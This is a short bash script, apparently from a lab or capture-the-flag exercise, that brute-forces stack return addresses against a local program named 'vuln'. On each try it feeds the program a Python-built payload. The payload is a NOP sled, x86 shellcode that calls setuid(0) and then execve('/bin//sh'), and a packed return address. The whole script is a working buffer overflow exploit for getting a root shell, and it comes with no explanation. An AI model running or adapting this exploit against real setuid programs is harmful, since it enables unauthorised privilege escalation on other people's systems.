#!/bin/bash
cd /home/test
for addr in 0xffffd490 0xffffd480 0xffffd498 0xffffd488 0xffffd4a0
do
  echo "Trying: $addr"
  ./vuln $(python3 -c "import sys, struct; addr = struct.pack('<I', $addr); sys.stdout.buffer.write(b'\x90'*78 + b'\x31\xc0\x31\xdb\xb0\x17\xcd\x80\x83\xec\x40\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x31\xd2\xb0\x0b\xcd\x80' + addr)")
done
